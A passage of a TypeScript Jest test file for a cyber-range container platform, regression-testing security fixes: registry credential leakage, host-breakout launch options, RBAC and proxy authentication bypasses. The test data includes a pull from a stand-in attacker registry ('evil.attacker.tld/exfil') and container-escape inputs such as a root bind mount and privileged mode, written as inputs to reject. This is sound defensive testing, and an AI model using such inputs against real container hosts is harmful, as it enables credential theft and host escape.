      cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
      ownerId: 'u2',
      node: { nodeKey: 'n2', name: 'n2', image: 'nginx:alpine', zoneKey: 'single', fixedIp: '172.30.0.3', subnetCidr: '172.30.0.0/24' },
    });
    await new Promise((r) => setTimeout(r, 10));
    releasePull();
    const [r1, r2] = await Promise.all([p1, p2]);
    expect(r1.hostKey).not.toBe(r2.hostKey);
    expect(driver.provisionWarmHost).toHaveBeenCalledTimes(1);
  });

  it('Bug #15: resetContainerNode cleans up orphan container on startContainer failure and allows subsequent reset', async () => {
    let startAttempts = 0;
    const removedIds: string[] = [];
    const mockDocker: Partial<DockerMtlsClientLike> = {
      ping: jest.fn(async () => true),
      createIsolatedBridgeNetwork: jest.fn(async () => ({ id: 'net-1' })),
      pullImage: jest.fn(async (image) => ({ image, statusLines: [] })),
      createContainer: jest.fn(async () => ({ id: `ctr-${startAttempts + 1}`, warnings: [] })),
      startContainer: jest.fn(async () => {
        startAttempts += 1;
        if (startAttempts === 2) {
          throw new Error('OCI runtime start failure');
        }
      }),
      stopContainer: jest.fn(async () => undefined),
      removeContainer: jest.fn(async (id: string) => {
        removedIds.push(id);
      }),
      close: jest.fn(),
    };
    const pool = new ContainerHostPoolService(
      { poolId: 'pool-reset', minWarmHosts: 0, maxPoolHosts: 2, idleTtlMs: 60_000, maxSingleContainersPerHost: 4 },
      { provisionWarmHost: jest.fn(), destroyHost: jest.fn(), attachPortToHost: jest.fn(), detachPortFromHost: jest.fn() },
      () => mockDocker as DockerMtlsClientLike,
    );
    const host = makeHost({ hostKey: 'single-1', activeSingleContainerIds: [] });
    pool.registerHost(host);
    await pool.scheduleSingleContainer({
      singleInstanceId: 'inst-r1',
      cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
      ownerId: 'u1',
      node: { nodeKey: 'web', name: 'web', image: 'nginx:alpine', zoneKey: 'single', fixedIp: '172.30.0.2', subnetCidr: '172.30.0.0/24' },
    });

    await expect(pool.resetContainerNode({ instanceId: 'inst-r1' })).rejects.toThrow(/OCI runtime start failure/);
    expect(removedIds).toContain('ctr-2');
    expect(pool.getHost('single-1', OS_SCOPE.cloudWorkspaceId)!.activeSingleContainerIds).not.toContain('ctr-2');

    // Retry succeeds cleanly without wedged container name or stale activeSingleContainerIds
    const retried = await pool.resetContainerNode({ instanceId: 'inst-r1' });
    expect(retried.status).toBe('running');
    expect(pool.getHost('single-1', OS_SCOPE.cloudWorkspaceId)!.activeSingleContainerIds).toEqual([retried.containerId]);
  });

  it('Bug #16: DockerMtlsClient.runHostMaintenanceCommand normalizes private registry image ref before inspect/pull/create', async () => {
    const client = new DockerMtlsClient({
      endpoint: 'https://10.90.0.10:2376',
      caCertPem: '-----BEGIN CERTIFICATE-----\nTEST\n-----END CERTIFICATE-----',
      clientCertPem: '-----BEGIN CERTIFICATE-----\nTEST\n-----END CERTIFICATE-----',
      clientKeyPem: '-----BEGIN PRIVATE KEY-----\nTEST\n-----END PRIVATE KEY-----',
      privateRegistryPullHost: '10.37.129.10:5000',
    });
    const requests: Array<{ method: string; path: string; body?: any }> = [];
    jest.spyOn(client as any, 'requestRaw').mockImplementation(async (method: any, path: any, options: any) => {
      requests.push({ method, path, body: options?.body });
      if (method === 'GET' && String(path).startsWith('/images/')) {
        return { statusCode: 200, body: '{}', headers: {} };
      }
      if (method === 'POST' && String(path).startsWith('/containers/create')) {
        return { statusCode: 201, body: JSON.stringify({ Id: 'maint-1' }), headers: {} };
      }
      if (method === 'POST' && String(path).includes('/wait')) {
        return { statusCode: 200, body: JSON.stringify({ StatusCode: 0 }), headers: {} };
      }
      return { statusCode: 200, body: 'ok', headers: {} };
    });

    const prevRegUrl = process.env.OPENSTACK_REGISTRY_URL;
    process.env.OPENSTACK_REGISTRY_URL = 'http://registry.internal:5000';
    try {
      const out = await client.runHostMaintenanceCommand({
        image: 'registry.internal:5000/cyber-range/alpine:3.20',
        command: ['echo ok'],
      });
      expect(out.exitCode).toBe(0);
      expect(requests[0]!.path).toBe(`/images/${encodeURIComponent('10.37.129.10:5000/cyber-range/alpine:3.20')}/json`);
      const createReq = requests.find((r) => r.path.startsWith('/containers/create'));
      expect(createReq?.body?.Image).toBe('10.37.129.10:5000/cyber-range/alpine:3.20');
    } finally {
      if (prevRegUrl === undefined) delete process.env.OPENSTACK_REGISTRY_URL;
      else process.env.OPENSTACK_REGISTRY_URL = prevRegUrl;
    }
  });

  // --- Wave 2 Deep-Audit Regression Tests ---

  it('Wave2 #1 (D1-P0-3): never leaks X-Registry-Auth to foreign registries, enforces snapshot permissions/namespaces, and blocks shared_single push=false', async () => {
    expect(apiPermissionRule('POST', '/admin/openstack/containers/inst-1/snapshot')).toMatchObject({
      all: ['range.instance.control', 'range.image.write'],
    });

    const client = new DockerMtlsClient({
      endpoint: 'https://10.90.0.10:2376',
      caCertPem: '-----BEGIN CERTIFICATE-----\nTEST\n-----END CERTIFICATE-----',
      clientCertPem: '-----BEGIN CERTIFICATE-----\nTEST\n-----END CERTIFICATE-----',
      clientKeyPem: '-----BEGIN PRIVATE KEY-----\nTEST\n-----END PRIVATE KEY-----',
      privateRegistryPullHost: '10.37.129.10:5000',
    });
    const seenHeaders: Array<Record<string, string> | undefined> = [];
    jest.spyOn(client as any, 'requestRaw').mockImplementation(async (_method: any, _path: any, options: any) => {
      seenHeaders.push(options?.headers);
      return { statusCode: 200, body: '{"status":"ok"}', headers: {} };
    });

    const auth = { username: 'robot', password: 'secret', serveraddress: '10.37.129.10:5000' };
    // Foreign attacker registry -> X-Registry-Auth MUST NOT be sent!
    await client.pullImage('evil.attacker.tld/exfil:latest', auth);
    expect(seenHeaders[0]?.['X-Registry-Auth']).toBeUndefined();

    // Matching workspace Harbor pullHost -> X-Registry-Auth IS sent
    await client.pullImage('10.37.129.10:5000/cyber-range/dvwa:v1', auth);
    expect(seenHeaders[1]?.['X-Registry-Auth']).toBeDefined();

    // Snapshot hardening in controller: non-admin outside own namespace, platform overwrite, helper image, shared_single push=false
    const lease = {
      id: 'lease-snap-1',
      cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
      hostKey: 'single-1',
      leaseKind: 'single_isolated',
      instanceId: 'inst-snap-1',
      ownerUserId: 'user-1',
      status: 'active',
      deploymentDetails: { containerId: 'ctr-1' },
      externalAccess: {},
    };
    const prismaMock = {
      openStackContainerImage: {
        findFirst: jest.fn(async () => ({ id: 'img-plat', ownerUserId: 'admin-1', visibility: 'platform' })),
      },
    };
    const ctrl = new ContainerRuntimeController(
      { getSingleDeployment: () => undefined, listRangeDeployments: () => [], snapshotContainerNode: jest.fn() } as any,
      { listLeases: async () => [lease], hydrateLeaseIntoPool: async () => true } as any,
      {} as any,
      undefined,
      undefined,
      undefined,
      prismaMock as any,
    );
    const userReq = { adminUser: { id: 'user-1', username: 'u1', role: 'user', isPlatformManager: false } } as any;
    await runInCloudWorkspace(OS_SCOPE, async () => {
      await expect(
        ctrl.snapshotContainer(userReq, 'inst-snap-1', { targetRepo: 'users/user-1/app', targetTag: 'v1', push: false }),
      ).rejects.toThrow(BadRequestException);
      await expect(
        ctrl.snapshotContainer(userReq, 'inst-snap-1', { targetRepo: 'lab/dvwa', targetTag: 'v1' }),
      ).rejects.toThrow(ForbiddenException);
      await expect(
        ctrl.snapshotContainer(userReq, 'inst-snap-1', { targetRepo: 'alpine', targetTag: '3.20' }),
      ).rejects.toThrow(ForbiddenException);
      await expect(
        ctrl.snapshotContainer(userReq, 'inst-snap-1', { targetRepo: 'users/user-1/shared', targetTag: 'v1' }),
      ).rejects.toThrow(ForbiddenException);
    });
  });

  it('Wave2 #2 (D1-P0-4): validates LaunchSingleContainerDto class, forbids host-breakout options, and restricts privileged/caps to platform admins in API and templates', async () => {
    const dto = plainToInstance(LaunchSingleContainerDto, {
      instanceId: 'inst-1',
      node: { image: 'nginx:alpine', cpuLimit: 100 },
    });
    const errors = await validate(dto);
    expect(errors.length).toBeGreaterThan(0);

    const ctrl = new ContainerRuntimeController({} as any, {} as any, {} as any);
    const userReq = { adminUser: { id: 'user-1', username: 'u1', role: 'user', isPlatformManager: false } } as any;
    const adminReq = { adminUser: { id: 'admin-1', username: 'admin', role: 'admin', isPlatformManager: true } } as any;

    await runInCloudWorkspace(OS_SCOPE, async () => {
      await expect(
        ctrl.launchSingleContainer(userReq, {
          instanceId: 'i1',
          node: { image: 'nginx:alpine', bindMounts: [{ source: '/', target: '/host' }] },
        } as any),
      ).rejects.toThrow(BadRequestException);
      await expect(
        ctrl.launchSingleContainer(adminReq, {
          instanceId: 'i2',
          node: { image: 'nginx:alpine', hostNetwork: true },
        } as any),
      ).rejects.toThrow(BadRequestException);
      await expect(
        ctrl.launchSingleContainer(userReq, {
          instanceId: 'i3',
          node: { image: 'nginx:alpine', ports: [{ containerPort: 80, hostPort: 8080 }] },
        } as any),
      ).rejects.toThrow(BadRequestException);
      await expect(
        ctrl.launchSingleContainer(userReq, {
          instanceId: 'i4',
          node: { image: 'nginx:alpine', privileged: true },
        } as any),
      ).rejects.toThrow(ForbiddenException);
    });

    // RangeTemplatesService also rejects breakout fields and non-admin privileged/capabilitiesAdd
    const tmplSvc = new RangeTemplatesService({} as any);
    expect(() =>
      (tmplSvc as any).assertTemplateContainerSecurityPolicy(
        { compiledProvisionSpec: { containers: [{ key: 'c1', bindMounts: [{ source: '/etc', target: '/etc' }] }] } },
        { id: 'admin-1', isPlatformManager: true },
      ),
    ).toThrow(BadRequestException);
    expect(() =>
      (tmplSvc as any).assertTemplateContainerSecurityPolicy(
        { compiledProvisionSpec: { containers: [{ key: 'c1', privileged: true }] } },
        { id: 'user-1', isPlatformManager: false },
      ),
    ).toThrow(ForbiddenException);
    expect(() =>
      (tmplSvc as any).assertTemplateContainerSecurityPolicy(
        { compiledProvisionSpec: { containers: [{ key: 'c1', privileged: true }] } },
        { id: 'admin-1', isPlatformManager: true },
      ),
    ).not.toThrow();
  });

  it('Wave2 #3 & #6 (D1-P0-5 & D1-P2-2): RBAC enforce uses PlatformAccessService, blocks cross-workspace fallback & revoked Bearer sessions, and fails closed on VNC static fallback', async () => {
    const prevRbac = process.env.PLATFORM_RBAC_MODE;
    const prevUpstream = process.env.OPENSTACK_NOVNC_UPSTREAM;
    const prevRequire = process.env.OPENSTACK_VNC_PROXY_REQUIRE_AUTH;
    const prevAllow = process.env.OPENSTACK_VNC_PROXY_ALLOW_UNAUTHENTICATED_FALLBACK;
    process.env.PLATFORM_RBAC_MODE = 'enforce';
    process.env.OPENSTACK_NOVNC_UPSTREAM = 'host.docker.internal:6080';
    delete process.env.OPENSTACK_VNC_PROXY_REQUIRE_AUTH;
    delete process.env.OPENSTACK_VNC_PROXY_ALLOW_UNAUTHENTICATED_FALLBACK;

    try {
      const resolveSpy = jest.fn(async () => ({
        id: 'demoted-admin',
        role: 'admin' as const,
        isPlatformManager: true,
        cloudWorkspaceId: null,
        selectedCloudWorkspaceId: null,
      }));
      const platformAccessMock = {
        // Legacy DB says isPlatformManager: true, but RBAC enforce demoted them!
        platformAdmin: jest.fn(async (actor: { id: string }) => actor.id === 'new-rbac-admin'),
      };
      const persistence = {
        findActiveLeaseByInstanceId: jest.fn(async () => ({
          id: 'lease-1',
          cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
          hostKey: 'host-1',
          instanceId: 'inst-1',
          ownerUserId: 'other-user',
          status: 'active',
          deploymentDetails: { containerId: 'ctr-1' },
          externalAccess: { mode: 'http_proxy', upstreamUrl: 'http://10.90.0.10:30001' },
        })),
        findActiveLeaseByInstanceIdAnyWorkspace: jest.fn(async () => ({
          id: 'lease-1',
          cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
          hostKey: 'host-1',
          instanceId: 'inst-1',
          ownerUserId: 'other-user',
          status: 'active',
          deploymentDetails: { containerId: 'ctr-1' },
          externalAccess: { mode: 'http_proxy', upstreamUrl: 'http://10.90.0.10:30001' },
        })),
      };
      const prismaMock = {
        platformUser: {
          findUnique: jest.fn(async ({ where }: any) => ({
            id: where.id,
            role: where.id === 'demoted-admin' ? 'admin' : 'user',
            isPlatformManager: where.id === 'demoted-admin',
            status: 'active',
            accountDeletedAt: null,
            accessBlockReasons: [],
          })),
        },
      };
      const bootstrapCtrl = new ContainerHostBootstrapController(
        new HostBootstrapTokenService({ tokenSecret: 'b'.repeat(40) }),
        new ContainerProxyAuthService('p'.repeat(64)),
        persistence as any,
        prismaMock as any,
        { verifyAccessToken: jest.fn(async () => ({ issuer: 'https://id.test', subject: 'sub-1' })) } as any,
        { resolve: resolveSpy } as any,
        undefined,
        platformAccessMock as any,
      );

      // Demoted legacy admin without workspaceId MUST NOT fall back to AnyWorkspace and MUST pass bearer token to resolve()!
      await expect(
        bootstrapCtrl.verifyContainerProxyAuth(
          '/container-proxy/inst-1/',
          undefined,
          'Bearer test-jwt-bearer',
          undefined,
          { setHeader: jest.fn() } as any,
        ),
      ).rejects.toThrow(ForbiddenException);
      expect(resolveSpy).toHaveBeenCalledWith({ issuer: 'https://id.test', subject: 'sub-1' }, 'test-jwt-bearer');
      expect(persistence.findActiveLeaseByInstanceIdAnyWorkspace).not.toHaveBeenCalled();

      // Newly created RBAC platform_admin (legacy role='user') IS authorized in ContainerExecWsGateway!
      const execTerminal = new ContainerExecTerminalService(
        { tokenSecret: 'e'.repeat(40) },
        { resolveDockerClient: async () => ({ createExec: async () => ({ id: 'e1' }), startExecStream: async () => ({ stream: new EventEmitter(), write: () => true, close: () => {} }) }) as any },
      );
      const gateway = new ContainerExecWsGateway(
        execTerminal,
        { getDockerClientForHost: jest.fn(), getSingleDeployment: jest.fn(), listRangeDeployments: jest.fn(() => []) } as any,
        undefined,
        persistence as any,
        prismaMock as any,
        platformAccessMock as any,
      );
      const tok = execTerminal.issueExecToken({
        userId: 'new-rbac-admin',
        workspaceId: OS_SCOPE.cloudWorkspaceId,
        instanceId: 'inst-1',
        hostKey: 'host-1',
        containerId: 'ctr-1',
      });
      const wsSock = new FakeSocket();
      await gateway.handleUpgrade(
        {
          url: '/ws/openstack/containers/inst-1/exec',
          headers: {
            host: 'range.example.com',
            origin: 'https://range.example.com',
            'sec-websocket-key': 'dGhlIHNhbXBsZSBub25jZQ==',
            'sec-websocket-protocol': `cexec-token.${tok.token}`,
          },
        } as any,
        wsSock as unknown as Duplex,
      );
      expect(wsSock.text()).toContain('101 Switching Protocols');

      // D1-P2-2: VNC proxy fails closed by default even when OPENSTACK_NOVNC_UPSTREAM is set
      await expect(
        bootstrapCtrl.verifyVncProxyAuth('/vnc-proxy/vnc_auto.html', undefined, undefined, { setHeader: jest.fn() } as any),
      ).rejects.toThrow(/缺失/);
    } finally {
      if (prevRbac === undefined) delete process.env.PLATFORM_RBAC_MODE;
      else process.env.PLATFORM_RBAC_MODE = prevRbac;
      if (prevUpstream === undefined) delete process.env.OPENSTACK_NOVNC_UPSTREAM;
      else process.env.OPENSTACK_NOVNC_UPSTREAM = prevUpstream;
      if (prevRequire === undefined) delete process.env.OPENSTACK_VNC_PROXY_REQUIRE_AUTH;
      else process.env.OPENSTACK_VNC_PROXY_REQUIRE_AUTH = prevRequire;
      if (prevAllow === undefined) delete process.env.OPENSTACK_VNC_PROXY_ALLOW_UNAUTHENTICATED_FALLBACK;
      else process.env.OPENSTACK_VNC_PROXY_ALLOW_UNAUTHENTICATED_FALLBACK = prevAllow;
    }
  });

  it('Wave2 #4 & #5 (D1-P1-4 & D1-P2-1): requires credentials.read on exec-token, blocks teaching instances on admin container endpoints, and redacts cloud-contexts for non-admins', async () => {
    expect(apiPermissionRule('POST', '/admin/openstack/containers/inst-1/exec-token')).toMatchObject({
      all: ['range.instance.control', 'range.credentials.read'],
    });

    // Teaching instance blocked for non-admin on ContainerRuntimeController, and creating lease rejected on exec-token
    const creatingLease = {
      id: 'lease-c',
      cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
      hostKey: 'pending',
      leaseKind: 'single_isolated',
      instanceId: 'inst-creating',
      ownerUserId: 'user-1',
      status: 'creating',
      deploymentDetails: { containerId: 'ctr-1' },
      externalAccess: {},
    };
    const teachingLease = {
      ...creatingLease,
      id: 'lease-t',
      instanceId: 'inst-teaching',
      status: 'active',
    };
    const prismaMock = {
      rangeInstance: {
        findUnique: jest.fn(async ({ where }: any) =>
          where.id === 'inst-teaching'
            ? { teachingAttemptId: 'att-1', teachingPaperItemId: 'item-1' }
            : { teachingAttemptId: null, teachingPaperItemId: null },
        ),
      },
    };
    const ctrl = new ContainerRuntimeController(
      { getSingleDeployment: () => undefined, listRangeDeployments: () => [] } as any,
      { listLeases: async () => [creatingLease, teachingLease] } as any,
      { issueExecToken: jest.fn() } as any,
      undefined,
      undefined,
      undefined,
      prismaMock as any,
    );
    const userReq = { adminUser: { id: 'user-1', username: 'u1', role: 'user', isPlatformManager: false } } as any;
    await runInCloudWorkspace(OS_SCOPE, async () => {
      await expect(ctrl.issueExecToken(userReq, 'inst-creating', {})).rejects.toThrow(BadRequestException);
      await expect(ctrl.issueExecToken(userReq, 'inst-teaching', {})).rejects.toThrow(ForbiddenException);
    });

    // D1-P2-1: CloudAccountContextsController.list redacts accountUid/providerConfig/imageImportBucket/lastError for non-admins
    const contextsCtrl = new CloudAccountContextsController(
      {
        list: async () => [
          {
            id: 'ctx-1',
            provider: 'openstack',
            displayName: 'OS',
            accountUid: 'secret-uid',
            regionId: 'RegionOne',
            zoneId: 'nova',
            imageImportBucket: 'secret-bucket',
            providerConfig: { authUrl: 'https://keystone.internal:5000/v3' },
            lastError: 'internal error',
            status: 'ready',
            isActive: true,
          },
        ],
      } as any,
      {} as any,
      {} as any,
    );
    const nonAdminList = await contextsCtrl.list(userReq);
    expect(nonAdminList[0]).toMatchObject({
      id: 'ctx-1',
      accountUid: '',
      imageImportBucket: '',
      providerConfig: null,
      lastError: null,
    });
  });

  it('Wave2 #7, #8 & #10: enforces learner TTL cap/deadlines, closes exec WS sessions, supports hybrid per-node http_proxy, and rejects expired attempts in forward_auth', async () => {
    // 1) Learner exec token TTL capped to remaining attempt deadline & maxSessionEndAt set
    const issueExecToken = jest.fn((args: any) => ({
      token: 'cexec-v1.mock.sig',
      payload: args,
      expiresAt: new Date(Date.now() + 30_000).toISOString(),
    }));
    const soonDeadline = Date.now() + 25_000;
    const teachingSvc = new TeachingInstancesService(
      {} as any,
      {} as any,
      {} as any,
      undefined,
      undefined,
      undefined,
      { issueExecToken } as any,
      new ContainerProxyAuthService('p'.repeat(64)),
    );
    jest.spyOn(teachingSvc as any, 'resolveOwnedRunningOpenStackContainerLease').mockResolvedValue({
      workspaceId: OS_SCOPE.cloudWorkspaceId,
      effectiveDeadline: soonDeadline,
      lease: {
        id: 'lease-hybrid-1',
        cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
        hostKey: 'host-1',
        leaseKind: 'range_hybrid',
        instanceId: 'range-1',
        ownerUserId: 'learner-1',
        status: 'active',
        deploymentDetails: {
          deployments: [
            {
              nodeKey: 'web',
              containerId: 'ctr-web',
              externalAccess: { mode: 'http_proxy', nodeKey: 'web', upstreamUrl: 'http://10.90.0.10:30011' },
            },
            {
              nodeKey: 'hidden-flag',
              containerId: 'ctr-flag',
              externalAccess: { mode: 'http_proxy', nodeKey: 'hidden-flag', upstreamUrl: 'http://10.90.0.10:30012' },
            },
          ],
          nodeExternalAccess: {
            web: { mode: 'http_proxy', nodeKey: 'web', upstreamUrl: 'http://10.90.0.10:30011' },
            'hidden-flag': { mode: 'http_proxy', nodeKey: 'hidden-flag', upstreamUrl: 'http://10.90.0.10:30012' },
          },
        },
        externalAccess: {},
      },
      row: { id: 'range-1', instanceMode: 'range', teachingAttemptId: 'att-1', teachingPaperItemId: 'item-1' },
    });
    jest.spyOn(teachingSvc as any, 'resolveVisibleTeachingRangeNodeKeys').mockResolvedValue(new Set(['web']));

    const learnerReq = { adminUser: { id: 'learner-1', role: 'user', isPlatformManager: false } } as any;
    await teachingSvc.learnerIssueContainerExecToken(learnerReq, 'range-1', { nodeKey: 'web', ttlSeconds: 300 });
    expect(issueExecToken).toHaveBeenCalledWith(
      expect.objectContaining({
        maxSessionEndAt: Math.floor(soonDeadline / 1000),
      }),
    );
    expect(issueExecToken.mock.calls[0]![0].ttlSeconds).toBeLessThanOrEqual(25);

    // 2) Hybrid per-node http_proxy works for visible node 'web' and blocks hidden node 'hidden-flag'
    const proxyHeaders: Record<string, string> = {};
    const learnerCtrl = new LearnerInstanceAccessController(teachingSvc);
    const proxyRes = await learnerCtrl.issueContainerProxySession(
      learnerReq,
      'range-1',
      'https',
      { setHeader: (k: string, v: string) => { proxyHeaders[k] = v; } } as any,
      'web',
    );
    expect(proxyRes.ok).toBe(true);
    expect(proxyRes.nodeKey).toBe('web');
    expect(proxyHeaders['Set-Cookie']).toContain('cr_cproxy=');

    await expect(
      learnerCtrl.issueContainerProxySession(
        learnerReq,
        'range-1',
        'https',
        { setHeader: jest.fn() } as any,
        'hidden-flag',
      ),
    ).rejects.toThrow(/无权/);

    // 3) verifyVncProxyAuth rejects expired/submitted teaching attempt bound to instanceId
    const vncPrisma = {
      platformUser: {
        findUnique: jest.fn(async () => ({ id: 'learner-1', status: 'active', accountDeletedAt: null, accessBlockReasons: [] })),
      },
      rangeInstance: {
        findUnique: jest.fn(async () => ({
          id: 'range-1',
          status: 'running',
          expiresAt: new Date(Date.now() + 60_000),
          teachingAttemptId: 'att-1',
          teachingAttempt: {
            state: 'submitted',
            deadline: new Date(Date.now() + 60_000),
            environmentCloseRequestedAt: new Date(),
            participant: { revokedAt: null, task: { closesAt: new Date(Date.now() + 60_000), class: { expiresAt: new Date(Date.now() + 60_000), deletedAt: null } } },
          },
        })),
      },
    };
    const vncAuth = new VncProxyAuthService(vncPrisma as any, 'v'.repeat(64));
    const vToken = vncAuth.issueVncProxyToken({
      userId: 'learner-1',
      workspaceId: OS_SCOPE.cloudWorkspaceId,
      instanceId: 'range-1',
      upstreamUrl: 'http://10.211.55.50:6080',
      ttlSeconds: 30,
    });
    const bootstrapCtrl = new ContainerHostBootstrapController(
      new HostBootstrapTokenService({ tokenSecret: 'b'.repeat(40) }),
      undefined,
      undefined,
      vncPrisma as any,
      undefined,
      undefined,
      vncAuth,
    );
    await expect(
      bootstrapCtrl.verifyVncProxyAuth(
        '/vnc-proxy/vnc_auto.html',
        `${VNC_PROXY_COOKIE_NAME}=${vToken.token}`,
        undefined,
        { setHeader: jest.fn() } as any,
      ),
    ).rejects.toThrow(ForbiddenException);

    // 4) D2-P1-4 & D2-P2-7: projectLearnerRangeNodes matches dnat-<nodeKey>-* and filters out hidden nodes & disallowed ports
    const portMappingsStub = {
      resolveWorkspaceAccessConfig: jest.fn(async () => ({ targetAccessMode: 'platform_port_mapping' })),
      listActiveMappingsForResources: jest.fn(async () => new Map([
        ['range-filter-1', [
          { nodeKey: 'dnat-web-80', protocol: 'tcp', targetPort: 80, publicPort: 30080, publicHost: 'ingress.local' },
          { nodeKey: 'dnat-web-22', protocol: 'tcp', targetPort: 22, publicPort: 30022, publicHost: 'ingress.local' },
          { nodeKey: 'dnat-flag-80', protocol: 'tcp', targetPort: 80, publicPort: 30081, publicHost: 'ingress.local' },
        ]],
      ])),
    };
    const filteringSvc = new TeachingInstancesService(
      { rangeInstance: { findUnique: jest.fn(async () => ({ runtimeTopologyGraph: null })) } } as any,
      {} as any,
      {} as any,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      portMappingsStub as any,
    );
    const projected = await (filteringSvc as any).projectLearnerRangeNodes(
      learnerReq,
      { type: 'attempt', attemptId: 'att-1' },
      {
        eligibility: { workspaceId: OS_SCOPE.cloudWorkspaceId, userId: 'learner-1' },
        configuration: {
          source: { cloudAccountContextId: 'ctx-1', cloudAccountUid: 'uid-1', regionId: 'r1', zoneId: 'z1', provider: 'openstack' },
          nodes: [
            { key: 'web', name: 'Web Node', kind: 'vm', ports: [80] },
          ],
        },
        rows: [{
          id: 'range-filter-1',
          cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
          cloudProvider: 'openstack',
          status: 'running',
          name: 'Range Filter Test',
          updatedAt: new Date(),
          expiresAt: new Date(Date.now() + 60_000),
          resourceSummary: { executionContext: {} },
          provisionJobs: [],
          singleInstanceConfig: null,
        }],
        busy: new Set(),
        pendingNodeActions: [],
      },
    );
    expect(projected).toHaveLength(1);
    expect(projected[0].platformPortMappings.map((m: any) => m.nodeKey)).toEqual(['dnat-web-80']);
    expect(projected[0].nodes).toHaveLength(1);
    expect(projected[0].nodes[0].platformPortMappings.map((m: any) => m.nodeKey)).toEqual(['dnat-web-80']);
  });

  it('Review #134 P0-1: blocks hidden container http_proxy fallback penetration and teaching-range Bearer direct bypass', async () => {
    const proxyAuth = new ContainerProxyAuthService('r'.repeat(64));
    const teachingSvc = new TeachingInstancesService(
      {} as any,
      {} as any,
      {} as any,
      undefined,
      undefined,
      undefined,
      undefined,
      proxyAuth,
    );
    const hiddenOnlyLease = {
      id: 'lease-hidden-1',
      cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
      hostKey: 'host-1',
      leaseKind: 'range_hybrid',
      instanceId: 'range-iso-1',
      ownerUserId: 'learner-1',
      status: 'active',
      // Only hidden-flag has http_proxy, mirrored into top-level externalAccess when proxyEntries.length === 1
      externalAccess: { mode: 'http_proxy', nodeKey: 'hidden-flag', upstreamUrl: 'http://10.90.0.10:30012' },
      deploymentDetails: {
        deployments: [
          { nodeKey: 'web', containerId: 'ctr-web' },
          {
            nodeKey: 'hidden-flag',
            containerId: 'ctr-flag',
            externalAccess: { mode: 'http_proxy', nodeKey: 'hidden-flag', upstreamUrl: 'http://10.90.0.10:30012' },
          },
        ],
        nodeExternalAccess: {
          'hidden-flag': { mode: 'http_proxy', nodeKey: 'hidden-flag', upstreamUrl: 'http://10.90.0.10:30012' },
        },
      },
    };
    jest.spyOn(teachingSvc as any, 'resolveOwnedRunningOpenStackContainerLease').mockResolvedValue({
      workspaceId: OS_SCOPE.cloudWorkspaceId,
      effectiveDeadline: Date.now() + 60_000,
      lease: hiddenOnlyLease,
      row: { id: 'range-iso-1', instanceMode: 'range', teachingAttemptId: 'att-1', teachingPaperItemId: 'item-1' },
    });
    jest.spyOn(teachingSvc as any, 'resolveVisibleTeachingRangeNodeKeys').mockResolvedValue(new Set(['web']));

    const learnerReq = { adminUser: { id: 'learner-1', role: 'user', isPlatformManager: false } } as any;
    // 1) Requesting visible node 'web' (no proxy) MUST NOT fall back to top-level externalAccess ('hidden-flag')
    await expect(
      teachingSvc.learnerIssueContainerProxySession(learnerReq, 'range-iso-1', 'https', { setHeader: jest.fn() } as any, 'web'),
    ).rejects.toThrow(ForbiddenException);

    // 2) Omitting nodeKey when top-level externalAccess belongs to hidden node 'hidden-flag' MUST be blocked
    await expect(
      teachingSvc.learnerIssueContainerProxySession(learnerReq, 'range-iso-1', 'https', { setHeader: jest.fn() } as any, undefined),
    ).rejects.toThrow(ForbiddenException);

    // 3) verifyContainerProxyAuth blocks direct Bearer access to teaching range instances AND prevents queryNodeKey overriding cookieNodeKey
    const activeTeachingPrisma = {
      platformUser: {
        findUnique: jest.fn(async () => ({ id: 'learner-1', role: 'user', status: 'active', isPlatformManager: false, cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId })),
      },
      rangeInstance: {
        findUnique: jest.fn(async () => ({
          id: 'range-iso-1',
          status: 'running',
          instanceMode: 'range',
          expiresAt: new Date(Date.now() + 60_000),
          teachingAttemptId: 'att-1',
          teachingAttempt: {
            state: 'in_progress',
            deadline: new Date(Date.now() + 60_000),
            environmentCloseRequestedAt: null,
            participant: { revokedAt: null, task: { closesAt: new Date(Date.now() + 60_000), class: { expiresAt: new Date(Date.now() + 60_000), deletedAt: null } } },
          },
        })),
      },
    };
    const bootstrapCtrl = new ContainerHostBootstrapController(
      new HostBootstrapTokenService({ tokenSecret: 'b'.repeat(40) }),
      proxyAuth,
      {
        listLeases: jest.fn(async () => [hiddenOnlyLease]),
        findActiveLeaseByInstanceId: jest.fn(async () => hiddenOnlyLease),
      } as any,
      activeTeachingPrisma as any,
      { verifyAccessToken: jest.fn(async () => ({ issuer: 'iss', subject: 'sub-1', authorizedParty: 'cyber-range' })) } as any,
      { resolve: jest.fn(async () => ({ id: 'learner-1', role: 'user', isPlatformManager: false, cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId })) } as any,
    );

    // Direct Bearer attempt targeting hidden-flag via queryNodeKey MUST be rejected with 403
    await expect(
      bootstrapCtrl.verifyContainerProxyAuth(
        '/container-proxy/range-iso-1/',
        undefined,
        'Bearer valid-learner-jwt',
        undefined,
        { setHeader: jest.fn() } as any,
        'hidden-flag',
      ),
    ).rejects.toThrow(ForbiddenException);

    // Cookie signed for 'web' with attacker queryNodeKey='hidden-flag' MUST NOT reach hidden-flag
    const webCookie = proxyAuth.issueProxyCookieToken({
      userId: 'learner-1',
      workspaceId: OS_SCOPE.cloudWorkspaceId,
      instanceId: 'range-iso-1',
      nodeKey: 'web',
      ttlSeconds: 60,
    });
    await expect(
      bootstrapCtrl.verifyContainerProxyAuth(
        '/container-proxy/range-iso-1/',
        `${CONTAINER_PROXY_COOKIE_NAME}=${webCookie.token}`,
        undefined,
        undefined,
        { setHeader: jest.fn() } as any,
        'hidden-flag',
      ),
    ).rejects.toThrow(ForbiddenException);
  });

  it('Review #134 P1-1, P1-2, P1-4, P1-6: selects multi-host lease by nodeKey, normalizes :443 registry host, preserves VM port mappings on container update, and prevents port mapping prefix/suffix collisions', async () => {
    // P1-1: Multi-host hybrid range lease selection in verifyContainerProxyAuth
    const proxyAuth = new ContainerProxyAuthService('m'.repeat(64));
    const host1Lease = {
      id: 'lease-h1',
